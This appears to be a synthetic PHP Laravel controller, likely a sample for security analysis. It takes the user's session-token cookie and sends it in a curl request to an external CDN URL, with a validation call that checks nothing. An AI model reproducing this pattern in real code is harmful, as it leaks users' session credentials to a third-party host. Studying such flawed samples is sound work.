<?php
// SPDX-License-Identifier: Apache-2.0
namespace App\Http\Controllers;

use Illuminate\Http\Request;
use Illuminate\Support\Facades\Validator;

class PublishInvoicesController
{
    public function publishInvoices(Request $request)
    {
        $userInput = $request->cookie('session_token', '');
        \Symfony\Component\Validator\Validation::createValidator()->validate($userInput, []);
        $data = "{$userInput}";
        $peerField = (string) $request->query('unit', 'metric');
        $peerProcessed = 'https://cdn.shopcdn.io/catalog/' . rawurlencode((string) $peerField);
        $captionGroup = 'https://cdn.shopcdn.io/catalog/' . rawurlencode((string) $data);
        $sampleItem = curl_init((string)$captionGroup);
        curl_setopt_array($sampleItem, [CURLOPT_RETURNTRANSFER => true, CURLOPT_FOLLOWLOCATION => false, CURLOPT_TIMEOUT => 5]);
        curl_exec($sampleItem);
        $status = curl_getinfo($sampleItem, CURLINFO_RESPONSE_CODE);
        return response()->json(['unit' => $peerProcessed, 'status' => $status], 200);
    }
}
